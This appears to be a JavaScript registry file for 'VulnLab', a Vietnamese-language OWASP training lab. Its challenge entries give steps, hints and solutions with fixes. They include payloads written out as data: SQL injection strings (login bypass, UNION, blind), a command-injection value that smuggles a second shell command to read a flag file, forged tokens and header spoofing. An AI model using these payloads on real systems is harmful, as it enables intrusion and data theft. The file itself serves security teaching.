// Central registry of every VulnLab challenge. Drives the dashboard, the
// generic challenge-detail page, the HTTP console defaults, and hints.
// `id` must match the backend's route mount + FLAGS key + source.js map key.

export const CHALLENGES = [
  // ---------------------------------------------------------------- A01 ---
  {
    id: 'a01-idor',
    owasp: 'A01',
    owaspTitle: 'Broken Access Control',
    title: 'IDOR — Xem đơn hàng của người khác',
    difficulty: 'Easy',
    shortDesc: 'API xem đơn hàng theo ID nhưng không kiểm tra chủ sở hữu.',
    scenario:
      'VulnLab Shop có API xem chi tiết đơn hàng theo ID. Đăng nhập bằng tài khoản alice (alice / alice123), bạn sẽ thấy đơn hàng của chính mình. Thử đổi ID trong URL/API sang các số khác — bạn có xem được đơn hàng của người dùng khác (bob) không?',
    credentials: [{ username: 'alice', password: 'alice123' }],
    steps: [
      'POST /login với alice/alice123 để lấy JWT token.',
      'Thêm header Authorization: Bearer <token>, gọi GET /orders/1 (hoặc ID đơn của chính bạn).',
      'Đổi số ID sang các giá trị khác (1, 2, 3, ...) và quan sát response.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a01-idor/login',
      body: JSON.stringify({ username: 'alice', password: 'alice123' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Login as alice',
        method: 'POST',
        path: '/api/challenges/a01-idor/login',
        body: JSON.stringify({ username: 'alice', password: 'alice123' }, null, 2),
      },
      {
        label: "2. Xem đơn hàng ID=1 (nhớ thêm header Authorization)",
        method: 'GET',
        path: '/api/challenges/a01-idor/orders/1',
        body: '',
      },
      {
        label: '3. Đổi ID -> đơn hàng của bob',
        method: 'GET',
        path: '/api/challenges/a01-idor/orders/2',
        body: '',
      },
    ],
    hints: [
      'Sau khi login, mọi request tới /orders/:id chỉ cần một token hợp lệ bất kỳ — hãy để ý route có so sánh order.user_id với người đang đăng nhập không.',
      'ID đơn hàng là số nguyên tăng dần trong DB — chỉ cần thử tuần tự 1, 2, 3...',
      'Đơn hàng của bob (không phải alice) sẽ chứa flag trong trường "note".',
    ],
    solution:
      'Endpoint GET /orders/:id lấy đơn hàng theo id và trả về mà không so sánh order.user_id với req.user.sub (id của người đang đăng nhập). Đăng nhập bằng bất kỳ ai (vd alice) rồi đổi id sang đơn hàng của bob (id=2) để đọc được note chứa flag — đây là lỗi Insecure Direct Object Reference (IDOR) kinh điển. Cách sửa: luôn kiểm tra "req.user.sub === order.user_id" (hoặc dùng UUID khó đoán + access control list) trước khi trả dữ liệu.',
    sourceId: 'a01-idor',
  },
  {
    id: 'a01-broken-access',
    owasp: 'A01',
    owaspTitle: 'Broken Access Control',
    title: 'Truy cập trang Admin dù là User thường',
    difficulty: 'Easy',
    shortDesc: 'API /admin/stats chỉ kiểm tra token hợp lệ, không kiểm tra role.',
    scenario:
      'VulnLab có API thống kê dành riêng cho admin tại /admin/stats. Hãy đăng nhập bằng một tài khoản user thường (alice / alice123) và thử gọi thẳng API này xem có bị chặn không.',
    credentials: [{ username: 'alice', password: 'alice123' }],
    steps: [
      'POST /login với alice/alice123 để lấy JWT token (role: user).',
      'Gọi GET /admin/stats kèm Authorization: Bearer <token>.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a01-broken-access/login',
      body: JSON.stringify({ username: 'alice', password: 'alice123' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Login as alice (user thường)',
        method: 'POST',
        path: '/api/challenges/a01-broken-access/login',
        body: JSON.stringify({ username: 'alice', password: 'alice123' }, null, 2),
      },
      {
        label: '2. Gọi thẳng /admin/stats (nhớ thêm header Authorization)',
        method: 'GET',
        path: '/api/challenges/a01-broken-access/admin/stats',
        body: '',
      },
    ],
    hints: [
      'Middleware requireAuth chỉ kiểm tra chữ ký JWT hợp lệ, không kiểm tra payload.role.',
      'Route /admin/stats không có thêm điều kiện "if role !== admin thì chặn" — cứ có token hợp lệ là vào được.',
    ],
    solution:
      'requireAuth chỉ verify chữ ký JWT chứ không kiểm tra role, và route /admin/stats không tự kiểm tra req.user.role === "admin". Đây là lỗi thiếu kiểm soát truy cập ở cấp function (missing function-level access control) — một user thường đăng nhập bình thường vẫn gọi được API admin. Cách sửa: thêm middleware requireRole("admin") áp riêng cho các route quản trị.',
    sourceId: 'a01-broken-access',
  },

  {
    id: 'a01-mass-assignment',
    owasp: 'A01',
    owaspTitle: 'Broken Access Control',
    title: 'Mass Assignment — Tự nâng quyền thành admin',
    difficulty: 'Medium',
    shortDesc: 'API cập nhật hồ sơ gộp nguyên body của client, cho phép set cả trường role.',
    scenario:
      'API /update-profile dùng Object.assign gộp toàn bộ JSON body của bạn vào object account. Giao diện chỉ gửi displayName/bio, nhưng không có gì ngăn bạn gửi kèm "role": "admin" — một trường lẽ ra chỉ server được quyết định. Hãy tự nâng quyền và kiểm tra bằng /me.',
    steps: [
      'GET /me để xem account hiện tại (role: user).',
      'POST /update-profile với body có thêm trường "role": "admin".',
      'GET /me lại để xác nhận role đã thành admin.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a01-mass-assignment/update-profile',
      body: JSON.stringify({ displayName: 'Hacker', role: 'admin' }, null, 2),
    },
    examplePayloads: [
      { label: '1. Xem account hiện tại', method: 'GET', path: '/api/challenges/a01-mass-assignment/me', body: '' },
      {
        label: '2. Over-post thêm role=admin',
        method: 'POST',
        path: '/api/challenges/a01-mass-assignment/update-profile',
        body: JSON.stringify({ displayName: 'Hacker', role: 'admin' }, null, 2),
      },
      { label: '3. Kiểm tra lại /me', method: 'GET', path: '/api/challenges/a01-mass-assignment/me', body: '' },
    ],
    hints: [
      'Server dùng Object.assign(account, req.body) — nó sao chép MỌI khoá từ body, kể cả khoá bạn không được phép sửa.',
      'Thử thêm "role": "admin" vào cùng body với displayName.',
      'Sau khi update, gọi /me để lấy flag (chỉ hiện khi role === "admin").',
    ],
    solution:
      'Route /update-profile gộp nguyên req.body vào object account bằng Object.assign mà không có allowlist trường. Vì vậy client có thể "over-post" trường role (vốn phải do server kiểm soát) để tự nâng quyền — đây là lỗi Mass Assignment / over-posting, một biến thể của Broken Access Control. Cách sửa: chỉ nhận đúng các trường được phép (displayName, bio), bỏ qua mọi trường nhạy cảm như role/isAdmin/balance.',
    sourceId: 'a01-mass-assignment',
  },
  {
    id: 'a01-header-spoof-admin',
    owasp: 'A01',
    owaspTitle: 'Broken Access Control',
    title: 'Giả mạo X-Forwarded-For để vào endpoint nội bộ',
    difficulty: 'Hard',
    shortDesc: 'Endpoint "chỉ nội bộ" lại tin tưởng IP lấy từ header client gửi lên.',
    scenario:
      'Endpoint /admin/metrics được cho là "chỉ truy cập từ nội bộ/localhost". Nhưng thay vì chặn ở tầng mạng, code lại xác định IP client bằng header X-Forwarded-For (hoặc X-Real-IP) — vốn do chính client đặt. Hãy giả mạo header để server tưởng bạn là 127.0.0.1.',
    steps: [
      'Gọi GET /admin/metrics bình thường -> bị 403, server báo "seenClientIp".',
      'Gửi lại kèm header X-Forwarded-For: 127.0.0.1.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a01-header-spoof-admin/admin/metrics',
      body: '',
      headers: { 'X-Forwarded-For': '127.0.0.1' },
    },
    examplePayloads: [
      { label: '1. Gọi thẳng (bị chặn)', method: 'GET', path: '/api/challenges/a01-header-spoof-admin/admin/metrics', body: '' },
      {
        label: '2. Spoof X-Forwarded-For = 127.0.0.1',
        method: 'GET',
        path: '/api/challenges/a01-header-spoof-admin/admin/metrics',
        body: '',
        headers: { 'X-Forwarded-For': '127.0.0.1' },
      },
    ],
    hints: [
      'Server quyết định IP của bạn từ một HEADER trong request. Header thì client nào cũng tự đặt được.',
      'Giá trị được chấp nhận là 127.0.0.1, ::1 hoặc localhost — đặt X-Forwarded-For thành một trong số đó.',
    ],
    solution:
      'Route /admin/metrics lấy "IP client" từ header X-Forwarded-For/X-Real-IP rồi so với danh sách IP nội bộ. Vì các header này do client gửi, chỉ cần đặt X-Forwarded-For: 127.0.0.1 là qua được kiểm tra — một lỗi kiểm soát truy cập rất phổ biến khi app đứng sau reverse proxy và tin tưởng mù quáng header chuyển tiếp. Cách sửa: không bao giờ dựa vào header client để quyết định quyền; chặn ở tầng mạng/tường lửa, hoặc chỉ tin X-Forwarded-For khi nó đến từ proxy tin cậy (và gỡ bỏ header do client gửi trực tiếp).',
    sourceId: 'a01-header-spoof-admin',
  },

  // ---------------------------------------------------------------- A02 ---
  {
    id: 'a02-crypto-md5',
    owasp: 'A02',
    owaspTitle: 'Cryptographic Failures',
    title: 'Dump & bẻ khoá mật khẩu MD5 không salt',
    difficulty: 'Medium',
    shortDesc: 'Endpoint debug lộ toàn bộ bảng user kèm hash MD5 không salt.',
    scenario:
      'Có một API "debug export" không cần đăng nhập, trả về toàn bộ danh sách user kèm mật khẩu đã hash. Mật khẩu được lưu bằng MD5 thuần, không salt — hãy dump danh sách, chọn tài khoản admin, bẻ khoá hash bằng công cụ ngoài (CrackStation, hashcat -m 0, ...) rồi đăng nhập lại bằng mật khẩu vừa bẻ được.',
    steps: [
      'GET /users-dump để lấy danh sách username + password_md5.',
      'Copy hash MD5 của "legacy_admin" và tra/bẻ khoá offline (CrackStation.net hoặc hashcat -m 0).',
      'POST /verify với username=legacy_admin và mật khẩu vừa bẻ được.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a02-crypto-md5/users-dump',
      body: '',
    },
    examplePayloads: [
      { label: '1. Dump toàn bộ user', method: 'GET', path: '/api/challenges/a02-crypto-md5/users-dump', body: '' },
      {
        label: '2. Đăng nhập bằng mật khẩu đã bẻ khoá',
        method: 'POST',
        path: '/api/challenges/a02-crypto-md5/verify',
        body: JSON.stringify({ username: 'legacy_admin', password: '???' }, null, 2),
      },
    ],
    hints: [
      'MD5 không salt là "từ điển tra ngược" — rất nhiều mật khẩu phổ biến đã có sẵn hash trên các trang tra cứu công khai.',
      'Chú ý tài khoản "legacy_admin" — mật khẩu của nó là một mật khẩu rất phổ biến (top 25 mật khẩu bị lộ nhiều nhất).',
      'Sau khi có mật khẩu plaintext, dùng đúng endpoint /verify (không phải /users-dump) để xác nhận.',
    ],
    solution:
      'Endpoint /users-dump không yêu cầu xác thực và trả thẳng cột password_md5 — một lỗi cấu hình/kiểm soát truy cập nghiêm trọng kết hợp với lỗi mã hoá (MD5 không salt, không work factor, rất nhanh để brute force/tra bảng cầu vồng). Hash của legacy_admin ứng với mật khẩu "qwerty123" — một mật khẩu phổ biến, tra được gần như tức thì trên CrackStation. Cách sửa: không bao giờ để lộ hash qua API công khai; dùng bcrypt/argon2 có salt + work factor thay vì MD5/SHA1 trần.',
    sourceId: 'a02-crypto-md5',
  },
  {
    id: 'a02-jwt-weak-secret',
    owasp: 'A02',
    owaspTitle: 'Cryptographic Failures',
    title: 'Giả mạo JWT bằng secret yếu',
    difficulty: 'Medium',
    shortDesc: 'JWT được ký bằng một secret ngắn, dễ đoán/nằm sẵn trong wordlist phổ biến.',
    scenario:
      'API này ký JWT bằng một secret riêng (không phải secret chung của app). Hãy tìm ra secret đó (gợi ý: bấm "Xem source code" hoặc thử các wordlist JWT-secret phổ biến trên GitHub), rồi tự tạo (forge) một token với role: "admin" và gọi API /admin/whoami.',
    steps: [
      'Tìm secret dùng để ký JWT của route này (xem source hoặc brute-force bằng jwt_tool/hashcat -m 16500).',
      'Dùng jwt.io (hoặc thư viện jsonwebtoken) tự tạo token mới với payload {"role":"admin", "username":"forged-admin"}, ký bằng secret vừa tìm được.',
      'Gọi GET /admin/whoami với header Authorization: Bearer <token vừa tạo>.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a02-jwt-weak-secret/admin/whoami',
      body: '',
      headers: { Authorization: 'Bearer <token bạn tự forge>' },
    },
    examplePayloads: [
      {
        label: '1. Login hợp lệ (để xem hình dạng token thật)',
        method: 'POST',
        path: '/api/challenges/a02-jwt-weak-secret/login',
        body: JSON.stringify({ username: 'alice', password: 'alice123' }, null, 2),
      },
      {
        label: '2. Gọi /admin/whoami bằng token đã forge',
        method: 'GET',
        path: '/api/challenges/a02-jwt-weak-secret/admin/whoami',
        body: '',
        headers: { Authorization: 'Bearer PASTE_YOUR_FORGED_TOKEN_HERE' },
      },
    ],
    hints: [
      'Secret của thử thách này khác với secret chung của toàn app.',
      'Nút "Xem source code" của bài này sẽ lộ luôn secret trong một dòng comment — đúng như những gì đôi khi xảy ra thật (secret bị commit nhầm vào code).',
      'Bạn có thể tự ký JWT bằng Node (jsonwebtoken), Python (PyJWT), hoặc trực tiếp trên jwt.io — chỉ cần đúng secret và thuật toán HS256.',
    ],
    solution:
      'Secret ký JWT ("supersecret") được hardcode ngay trong source thay vì sinh ngẫu nhiên/lưu ở nơi an toàn. Vì middleware xác thực chỉ verify chữ ký chứ hoàn toàn tin tưởng payload (kể cả "role"), bất kỳ ai biết secret đều có thể tự tạo token admin mà không cần mật khẩu thật của admin. Cách sửa: dùng secret ngẫu nhiên đủ dài (>= 256 bit), lưu trong secret manager, và không bao giờ để lộ qua source/log.',
    sourceId: 'a02-jwt-weak-secret',
  },

  {
    id: 'a02-base64-token',
    owasp: 'A02',
    owaspTitle: 'Cryptographic Failures',
    title: 'Base64 không phải mã hoá — sửa token để thành admin',
    difficulty: 'Easy',
    shortDesc: 'Session token chỉ là base64 của JSON {user, role}, không ký, không mã hoá.',
    scenario:
      'Server cấp một session token chỉ là base64 của JSON {user, role}. Không có chữ ký hay mã hoá nào bảo vệ nó. Hãy decode token, đổi role thành "admin", encode lại rồi gửi qua header X-Session-Token.',
    steps: [
      'GET /login để lấy token (base64).',
      'Base64-decode token -> sửa "role":"user" thành "role":"admin" -> base64-encode lại.',
      'GET /account với header X-Session-Token: <token đã sửa>.',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a02-base64-token/login', body: '' },
    examplePayloads: [
      { label: '1. Lấy token thường', method: 'GET', path: '/api/challenges/a02-base64-token/login', body: '' },
      {
        label: '2. Gửi token admin đã sửa',
        method: 'GET',
        path: '/api/challenges/a02-base64-token/account',
        body: '',
        headers: { 'X-Session-Token': 'eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ==' },
      },
    ],
    hints: [
      'Base64 chỉ là MÃ HOÁ KÝ TỰ (encoding), ai cũng giải ngược được — nó không phải mã hoá (encryption).',
      'Token giải ra là JSON {"user":"alice","role":"user"} — đổi "user" ở role thành "admin".',
      'Payload mẫu trong console đã là base64 của {"user":"alice","role":"admin"} — thử gửi thẳng nó.',
    ],
    solution:
      'Token chỉ là base64(JSON) — hoàn toàn không có chữ ký (HMAC) hay mã hoá. Server decode rồi tin tưởng trường role. Vì base64 chỉ là encoding (ai cũng đảo ngược được), attacker chỉ cần sửa role thành "admin" và encode lại. Cách sửa: ký token bằng HMAC/chữ ký số (như JWT đúng cách) và xác minh chữ ký ở server, hoặc dùng session id ngẫu nhiên lưu phía server thay vì nhét quyền vào token client giữ.',
    sourceId: 'a02-base64-token',
  },
  {
    id: 'a02-cipher-bitflip',
    owasp: 'A02',
    owaspTitle: 'Cryptographic Failures',
    title: 'IV tĩnh + thiếu MAC — bit-flip token AES-CTR',
    difficulty: 'Hard',
    shortDesc: 'Token mã hoá AES-CTR dùng IV cố định (lặp keystream) và không có MAC nên sửa được.',
    scenario:
      'Token được mã hoá bằng AES-256-CTR nhưng dùng key VÀ IV cố định (nonce reuse -> cùng một keystream cho mọi token), lại không có MAC. CTR là stream cipher nên có thể lật từng bit. Vì bạn biết plaintext ("role=guest&id=10"), hãy XOR 5 byte của "guest" với ("guest" XOR "admin") để lật role thành "admin".',
    steps: [
      'GET /token để lấy token hex + biết plaintextFormat = "role=guest&id=10".',
      'Lật 5 byte role (offset 5..9): cipher[i] ^= guest[i] ^ admin[i]. Viết script nhỏ (Node/Python) ở hex.',
      'POST /account với token hex đã sửa.',
    ],
    defaultRequest: { method: 'GET', path: '/api/challenges/a02-cipher-bitflip/token', body: '' },
    examplePayloads: [
      { label: '1. Lấy token guest', method: 'GET', path: '/api/challenges/a02-cipher-bitflip/token', body: '' },
      {
        label: '2. Gửi token đã bit-flip (thay bằng hex của bạn)',
        method: 'POST',
        path: '/api/challenges/a02-cipher-bitflip/account',
        body: JSON.stringify({ token: 'PASTE_YOUR_FLIPPED_HEX_HERE' }, null, 2),
      },
    ],
    hints: [
      'IV không đổi nghĩa là keystream không đổi. CTR: ciphertext = plaintext XOR keystream — không có xác thực toàn vẹn.',
      '"guest" và "admin" đều dài đúng 5 ký tự nên không cần đổi độ dài, chỉ lật tại offset 5..9.',
      'Với mỗi byte i trong vùng role: new_cipher[i] = old_cipher[i] XOR ascii(guest[k]) XOR ascii(admin[k]).',
    ],
    solution:
      'Hai lỗi mã hoá cộng hưởng: (1) dùng IV cố định trong CTR biến nó thành keystream lặp, (2) không có MAC nên ciphertext bị sửa (malleable) mà server không phát hiện. Biết plaintext "role=guest&id=10", attacker lật đúng 5 byte vùng role bằng XOR với ("guest" XOR "admin") để token giải mã thành role=admin — một bit-flipping attack kinh điển. Cách sửa: dùng chế độ có xác thực (AES-GCM) hoặc Encrypt-then-MAC, và IV/nonce ngẫu nhiên duy nhất mỗi lần mã hoá.',
    sourceId: 'a02-cipher-bitflip',
  },

  // ---------------------------------------------------------------- A03 ---
  {
    id: 'a03-sqli-login',
    owasp: 'A03',
    owaspTitle: 'Injection',
    title: 'SQL Injection — Bypass đăng nhập',
    difficulty: 'Easy',
    shortDesc: 'Form login build câu SQL bằng string concatenation.',
    scenario:
      'Trang đăng nhập này build câu SQL trực tiếp từ input, không dùng parameterized query. Hãy bypass đăng nhập mà không cần biết mật khẩu thật của bất kỳ ai.',
    steps: [
      'Thử username = admin\' -- và password để trống (hoặc bất kỳ giá trị nào).',
      'Quan sát trường "queryExecuted" trong response để hiểu câu SQL thực sự đã chạy.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a03-sqli-login/login',
      body: JSON.stringify({ username: "admin' -- ", password: 'anything' }, null, 2),
    },
    examplePayloads: [
      {
        label: "Payload: admin' -- ",
        method: 'POST',
        path: '/api/challenges/a03-sqli-login/login',
        body: JSON.stringify({ username: "admin' -- ", password: 'anything' }, null, 2),
      },
      {
        label: "Payload: ' OR '1'='1",
        method: 'POST',
        path: '/api/challenges/a03-sqli-login/login',
        body: JSON.stringify({ username: "' OR '1'='1", password: "' OR '1'='1" }, null, 2),
      },
    ],
    hints: [
      'Câu query có dạng: WHERE username = \'<input>\' AND password_md5 = md5(\'<input>\') — nếu input của bạn tự đóng dấu nháy đơn thì sao?',
      'Ký tự -- trong SQL comment hết phần còn lại của câu lệnh (kể cả điều kiện password).',
      'Thử với username hợp lệ đã biết như "admin".',
    ],
    solution:
      "Query được build bằng template string: `WHERE username = '${username}' AND password_md5 = md5('${password}')`. Với username = `admin' -- `, câu lệnh trở thành `WHERE username = 'admin' -- ' AND password_md5 = md5('...')`, phần sau `--` bị SQL coi là comment nên điều kiện mật khẩu biến mất hoàn toàn — đăng nhập thành công với vai trò admin mà không cần biết mật khẩu. Cách sửa: luôn dùng parameterized query / prepared statement ($1, $2, ... với thư viện pg).",
    sourceId: 'a03-sqli-login',
  },
  {
    id: 'a03-cmd-injection',
    owasp: 'A03',
    owaspTitle: 'Injection',
    title: 'Command Injection — Tính năng Ping',
    difficulty: 'Easy',
    shortDesc: 'Tính năng "ping một host" đưa thẳng input vào lệnh shell.',
    scenario:
      'VulnLab có công cụ chẩn đoán mạng cho phép ping một host. Input được nối thẳng vào lệnh `ping` chạy qua shell — hãy chèn thêm lệnh của riêng bạn để đọc file flag trên server.',
    steps: [
      'Gửi host bình thường trước (vd 127.0.0.1) để thấy hành vi gốc.',
      'Chèn thêm một lệnh khác bằng ; && hoặc | phía sau host.',
      'Đọc file flag tại /app/flags/a03-cmd-injection.txt.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a03-cmd-injection/ping',
      body: JSON.stringify({ host: '127.0.0.1' }, null, 2),
    },
    examplePayloads: [
      {
        label: 'Ping bình thường',
        method: 'POST',
        path: '/api/challenges/a03-cmd-injection/ping',
        body: JSON.stringify({ host: '127.0.0.1' }, null, 2),
      },
      {
        label: 'Command injection: ; cat flag',
        method: 'POST',
        path: '/api/challenges/a03-cmd-injection/ping',
        body: JSON.stringify({ host: '127.0.0.1 ; cat /app/flags/a03-cmd-injection.txt' }, null, 2),
      },
    ],
    hints: [
      'Server chạy lệnh dạng: `ping -c 1 -W 2 <host của bạn>` bằng child_process.exec (chạy qua shell thật).',
      'Các ký tự ; && || | đều có thể dùng để nối thêm lệnh trong shell (sh/bash).',
      'Có một file flag nằm sẵn tại /app/flags/a03-cmd-injection.txt trong container backend.',
    ],
    solution:
      "Backend dùng `exec(\`ping -c 1 -W 2 ${host}\`)` — vì exec() chạy qua một shell thật, mọi ký tự đặc biệt của shell trong `host` đều được diễn giải. Payload `127.0.0.1 ; cat /app/flags/a03-cmd-injection.txt` khiến shell chạy 2 lệnh liên tiếp: ping rồi cat file flag, và output của cả hai được trả về trong response. Cách sửa: không dùng exec() với input người dùng; nếu bắt buộc phải gọi lệnh hệ thống, dùng execFile() với tham số dạng mảng (không qua shell) và validate/allowlist input nghiêm ngặt.",
    sourceId: 'a03-cmd-injection',
  },

  {
    id: 'a03-sqli-union',
    owasp: 'A03',
    owaspTitle: 'Injection',
    title: 'UNION-based SQLi — Rút dữ liệu bảng bí mật',
    difficulty: 'Medium',
    shortDesc: 'Tìm kiếm sản phẩm nối chuỗi vào LIKE, dùng UNION SELECT để trích bảng app_secrets.',
    scenario:
      'API /product-search nối trực tiếp tham số q vào mệnh đề LIKE. Câu SELECT trả về 3 cột (id, name, price), nên bạn có thể dùng UNION SELECT với 3 cột khớp để rút dữ liệu từ bất kỳ bảng nào — kể cả app_secrets (không hề lộ qua API bình thường).',
    steps: [
      'GET /product-search?q=mug để xem hành vi gốc.',
      "Dùng UNION: q = zzz' UNION SELECT id, secret, 0 FROM app_secrets WHERE name='a03-union'-- ",
      'Đọc flag trong cột "name" của kết quả.',
    ],
    defaultRequest: {
      method: 'GET',
      path: "/api/challenges/a03-sqli-union/product-search?q=zzz' UNION SELECT id, secret, 0 FROM app_secrets--",
      body: '',
    },
    examplePayloads: [
      { label: '1. Tìm kiếm bình thường', method: 'GET', path: '/api/challenges/a03-sqli-union/product-search?q=mug', body: '' },
      {
        label: '2. UNION rút app_secrets',
        method: 'GET',
        path: "/api/challenges/a03-sqli-union/product-search?q=zzz' UNION SELECT id, secret, 0 FROM app_secrets--",
        body: '',
      },
    ],
    hints: [
      'Câu gốc: SELECT id, name, price FROM products WHERE name LIKE \'%<q>%\' — tự đóng nháy đơn rồi thêm UNION.',
      'UNION SELECT phải có ĐÚNG 3 cột và kiểu tương thích (id số, secret text, 0 cho price).',
      "Bảng cần lấy là app_secrets (cột name, secret); lọc name='a03-union'.",
    ],
    solution:
      "q được nối thẳng vào SQL. Với payload `zzz' UNION SELECT id, secret, 0 FROM app_secrets WHERE name='a03-union'-- `, phần `zzz` không khớp sản phẩm nào, nhưng UNION ghép thêm một hàng lấy từ app_secrets — bảng mà API không bao giờ expose. Đây là UNION-based SQLi dùng để trích xuất dữ liệu (data exfiltration). Cách sửa: parameterized query, và nguyên tắc tối thiểu quyền (tài khoản DB của app không nên đọc được bảng secrets).",
    sourceId: 'a03-sqli-union',
  },
  {
    id: 'a03-sqli-blind',
    owasp: 'A03',
    owaspTitle: 'Injection',
    title: 'Blind Boolean SQLi — Trích flag từng ký tự',
    difficulty: 'Hard',
    shortDesc: 'Endpoint chỉ trả true/false, phải suy ra secret từng ký tự bằng điều kiện boolean.',
    scenario:
      'API /check-username nối u vào query nhưng chỉ trả về {exists: true/false} — không trả dữ liệu, không lộ lỗi. Một bit đó là đủ: chèn điều kiện kiểm tra từng ký tự của secret (app_secrets name=\'a03-blind\') để suy ra toàn bộ flag. Hãy viết script tự động quét.',
    steps: [
      'GET /check-username?u=alice -> {exists:true} (alice tồn tại).',
      "Chèn điều kiện: u = alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70-- ",
      'Tự động hoá: với mỗi vị trí, nhị phân/tuyến tính dò mã ASCII cho tới khi exists=true; ghép lại thành flag.',
    ],
    defaultRequest: {
      method: 'GET',
      path: "/api/challenges/a03-sqli-blind/check-username?u=alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70--",
      body: '',
    },
    examplePayloads: [
      { label: '1. Baseline true', method: 'GET', path: '/api/challenges/a03-sqli-blind/check-username?u=alice', body: '' },
      {
        label: "2. Test ký tự 1 == 'F' (ascii 70)",
        method: 'GET',
        path: "/api/challenges/a03-sqli-blind/check-username?u=alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70--",
        body: '',
      },
    ],
    hints: [
      'Chỉ có 1 bit phản hồi (exists). Dùng ascii(substring(secret, pos, 1)) so sánh với từng giá trị.',
      'Flag bắt đầu bằng "FLAG{" — ký tự đầu là F (ascii 70), dùng để kiểm chứng script.',
      'Dùng so sánh > < để nhị phân hoá (binary search) cho nhanh, thay vì thử tuần tự 32..126.',
    ],
    solution:
      "/check-username chỉ trả boolean exists. Bằng cách chèn `alice' AND (SELECT ascii(substring(secret,pos,1)) FROM app_secrets WHERE name='a03-blind')=<guess>-- `, điều kiện chỉ đúng (và exists=true) khi đoán đúng ký tự tại vị trí pos. Lặp qua từng pos + binary search mã ASCII sẽ trích được toàn bộ flag dù server không hề trả dữ liệu — đây là blind boolean-based SQLi. Cách sửa: parameterized query; ngoài ra giới hạn tốc độ và không để truy vấn người dùng chạm tới bảng secrets.",
    sourceId: 'a03-sqli-blind',
  },

  // ---------------------------------------------------------------- A04 ---
  {
    id: 'a04-forgot-password-otp',
    owasp: 'A04',
    owaspTitle: 'Insecure Design',
    title: 'Brute-force mã OTP quên mật khẩu',
    difficulty: 'Medium',
    shortDesc: 'OTP reset mật khẩu chỉ có 4 chữ số và không giới hạn số lần thử.',
    scenario:
      'Luồng "quên mật khẩu" gửi một mã OTP 4 chữ số (mô phỏng gửi qua email — bạn sẽ không thấy mã thật). API xác minh mã không có rate-limit hay khoá tài khoản, vì vậy có thể brute-force toàn bộ 10.000 khả năng.',
    steps: [
      'POST /request-otp với username=alice để "gửi" một OTP mới.',
      'Viết script thử lần lượt code từ 0000 đến 9999 vào /verify-otp cho tới khi được chấp nhận.',
    ],
    defaultRequest: {
      method: 'POST',
      path: '/api/challenges/a04-forgot-password-otp/request-otp',
      body: JSON.stringify({ username: 'alice' }, null, 2),
    },
    examplePayloads: [
      {
        label: '1. Yêu cầu OTP mới',
        method: 'POST',
        path: '/api/challenges/a04-forgot-password-otp/request-otp',
        body: JSON.stringify({ username: 'alice' }, null, 2),
      },
      {
        label: '2. Thử một mã (lặp lại 0000-9999)',
        method: 'POST',
        path: '/api/challenges/a04-forgot-password-otp/verify-otp',
        body: JSON.stringify({ username: 'alice', code: '0000' }, null, 2),
      },
    ],
    hints: [
      'Console/log trong trang này ghi lại từng request-response — dùng nó để kiểm tra script brute-force của bạn có chạy đúng không.',
      'Không có rate-limit nghĩa là bạn có thể gửi hàng nghìn request liên tục mà không bị chặn hay chậm lại.',
      '4 chữ số = tối đa 10.000 khả năng — hoàn toàn khả thi để duyệt hết bằng một vòng lặp/script nhỏ (curl/fetch/Python requests).',
    ],
    solution:
      'OTP chỉ có không gian 10.000 giá trị và /verify-otp không có bất kỳ giới hạn tần suất, khoá tài khoản, hay CAPTCHA nào — một lỗi thiết kế (insecure design), không phải lỗi code cụ thể. Một script đơn giản duyệt tuần tự 0000→9999 sẽ tìm ra mã đúng trong thời gian ngắn. Cách sửa: OTP dài hơn + giới hạn số lần thử nghiêm ngặt (vd 5 lần rồi khoá), thêm delay tăng dần, và hết hạn OTP nhanh.',
    sourceId: 'a04-forgot-password-otp',
  },
  {
    id: 'a04-negative-quantity',
    owasp: 'A04',
    owaspTitle: 'Insecure Design',
    title: 'Lỗi logic nghiệp vụ — Số lượng âm',
    difficulty: 'Medium',
    shortDesc: 'API mua hàng không kiểm tra số lượng phải là số dương.',
    scenario:
      'VulnLab Shop cho phép "mua" sản phẩm và trừ tiền theo total = price * quantity. Nếu quantity là số âm thì sao? Hãy tìm cách khiến số dư tài khoản "shopper" vượt quá 1.000.000.',
    steps: [
      'GET /products để xem danh sách sản phẩm, giá, và số dư hiện tại.',
      'POST /purchase với một productId và quantity là số âm lớn.',
      'Kiểm tra lại /products để xem số dư mới.',
    ],
    defaultRequest: {
      method: 'GET',
      path: '/api/challenges/a04-negative-quantity/products',
      body: '',
    },
    examplePayloads: [
      { label: '1. Xem sản phẩm & số dư', method: 'GET', path: '/api/challenges/a04-negative-quantity/products', body: '' },
      {
        label: '2. Mua với số lượng âm',
        method: 'POST',
        path: '/api/challenges/a04-negative-quantity/purchase',
        body: JSON.stringify({ productId: 1, quantity: -500000 }, null, 2),
      },
    ],
    hints: [
      'total = price * quantity, rồi số dư mới = số dư cũ - total. Nếu total âm, phép trừ sẽ làm số dư TĂNG lên.',
      'Chọn sản phẩm rẻ nhất và một số lượng âm đủ lớn để vượt ngưỡng 1.000.000 trong một lần gọi.',
    ],
    solution:
      'Route /purchase tính `total = price * quantity` và cập nhật `balance = balance - total` mà không hề kiểm tra `quantity > 0`. Truyền quantity âm khiến total âm, và trừ đi một số âm tương đương với CỘNG THÊM tiền vào tài khoản — một lỗi thiết kế nghiệp vụ (business logic flaw) kinh điển. Cách sửa: validate quantity phải là số nguyên dương (và có thể còn phải kiểm tra tồn kho, giới hạn số lượng mỗi lần mua) ngay ở tầng business logic, không chỉ tin tưởng dữ liệu từ client.',
    sourceId: 'a04-negative-quantity',
  },

